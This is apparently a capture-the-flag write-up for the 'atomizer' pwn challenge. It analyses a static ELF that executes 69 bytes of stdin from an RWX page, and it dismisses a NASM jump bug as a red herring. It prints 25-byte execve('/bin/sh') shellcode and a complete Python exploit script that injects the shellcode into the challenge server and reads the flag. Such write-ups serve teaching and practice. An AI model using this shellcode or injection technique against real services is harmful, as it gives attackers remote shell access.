## Challenge Description

> I hate it when something is not exactly the way I want it. So I just throw it away.

> 52.59.124.14:5020 

We're provided with a static x86-64 ELF binary (`atomizer`) assembled from NASM.

---
### Binary Information

```bash
$ file atomizer
atomizer: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, not stripped
```

The binary is statically linked and not stripped, making analysis easier.

### Disassembly Overview

Using `objdump -d atomizer`, we can see the program flow:

```asm
0000000000401000 <_start>:
  401011:  b8 09 00 00 00          mov    $0x9,%eax          ; mmap syscall
  401016:  bf 00 00 77 07          mov    $0x7770000,%edi    ; address
  40101b:  be 00 10 00 00          mov    $0x1000,%esi       ; size (4096 bytes)
  401020:  ba 07 00 00 00          mov    $0x7,%edx          ; PROT_READ|WRITE|EXEC
  401025:  41 ba 32 00 00 00       mov    $0x32,%r10d        ; MAP_PRIVATE|ANONYMOUS|FIXED
  401035:  0f 05                   syscall                   ; mmap

000000000040104f <_start.read_loop>:
  40104f:  b8 00 00 00 00          mov    $0x0,%eax          ; read syscall
  401054:  31 ff                   xor    %edi,%edi          ; fd = 0 (stdin)
  401056:  48 8d b3 00 00 77 07    lea    0x7770000(%rbx),%rsi ; buffer
  40105d:  ba 45 00 00 00          mov    $0x45,%edx         ; count = 69 bytes
  401064:  0f 05                   syscall                   ; read

  401083:  e9 78 ef 36 07          jmp    7770000            ; jump to shellcode
```

### Binary Behavior

The program performs the following steps:

1. **Banner Output**: Prints "== BUG ATOMIZER ==\nMix drops of pesticide. Too much or too little and it won't spray."
2. **Memory Mapping**: Creates an RWX (Read-Write-Execute) page at address `0x7770000` with size `0x1000` (4096 bytes)
3. **Input Reading**: Reads exactly **69 bytes** (`0x45`) from stdin into the mmap'd region
4. **Success Message**: Prints "[atomizer] *pssshhht* ... releasing your mixture."
5. **Execution**: Jumps to `0x7770000` to execute our shellcode

### The NASM Bug (Red Herring)

The distributed binary contains a buggy jump instruction at offset `0x401083`:

```
e9 78 ef 36 07  →  jmp 0x7B71084
```

This jump is incorrectly calculated due to a NASM assembler bug where the relative displacement was computed as `target - 4` instead of `target - RIP_after_instruction`. This causes the local binary to crash immediately with a SIGSEGV when it tries to jump to an unmapped address.

**However**, the challenge description hints that the server runs a **corrected version** where the jump properly targets `0x7770000`. The phrase "I hate it when something is not exactly the way I want it. So I just throw it away" suggests the author "threw away" the buggy binary for server deployment.

---

## Exploitation

### Strategy

Since the remote server executes our shellcode at `0x7770000`, we need to:
1. Craft a shellcode that spawns `/bin/sh`
2. Keep it under 69 bytes (plenty of space)
3. The server uses an inetd-style setup where stdin/stdout are the TCP socket

### Shellcode Development

We'll use a compact `execve("/bin/sh", NULL, NULL)` shellcode:

```asm
xor eax, eax                    ; zero out rax
push rax                        ; push null terminator
mov rbx, 0x68732f6e69622f      ; "/bin/sh" string
push rbx                        ; push string onto stack
mov rdi, rsp                    ; rdi = pointer to "/bin/sh"
xor esi, esi                    ; argv = NULL
xor edx, edx                    ; envp = NULL
mov al, 59                      ; execve syscall number
syscall                         ; execute
```

Assembled shellcode (25 bytes):
```
31c05048bb2f62696e2f736800534889e731f631d2b03b0f05
```

### Exploit Script

```python
#!/usr/bin/env python3
import socket
import time

HOST = '52.59.124.14'
PORT = 5020
INPUT_SIZE = 0x45  # 69 bytes

# execve("/bin/sh", NULL, NULL) shellcode - 25 bytes
shellcode = (
    b'\x31\xc0'                                      # xor eax, eax
    b'\x50'                                          # push rax
    b'\x48\xbb\x2f\x62\x69\x6e\x2f\x73\x68\x00'    # mov rbx, "/bin/sh\0"
    b'\x53'                                          # push rbx
    b'\x48\x89\xe7'                                  # mov rdi, rsp
    b'\x31\xf6'                                      # xor esi, esi
    b'\x31\xd2'                                      # xor edx, edx
    b'\xb0\x3b'                                      # mov al, 59
    b'\x0f\x05'                                      # syscall
)

# Pad with NOPs to 69 bytes
payload = shellcode + b'\x90' * (INPUT_SIZE - len(shellcode))

# Connect
s = socket.create_connection((HOST, PORT), timeout=10)
s.settimeout(3)

# Receive banner (92 bytes)
banner = b''
while len(banner) < 92:
    banner += s.recv(4096)

# Send shellcode
s.sendall(payload)

# Drain "ok" message
time.sleep(0.3)
try:
    while True:
        s.recv(4096)
except socket.timeout:
    pass

# Execute commands
s.sendall(b'cat /home/user/flag\n')
time.sleep(1)

# Receive flag
data = b''
try:
    while True:
        s.settimeout(2)
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass

print(data.decode(errors='replace'))
s.close()
```


>`ENO{GIVE_ME_THE_RIGHT_AMOUNT_OF_ATOMS_TO_WIN}`

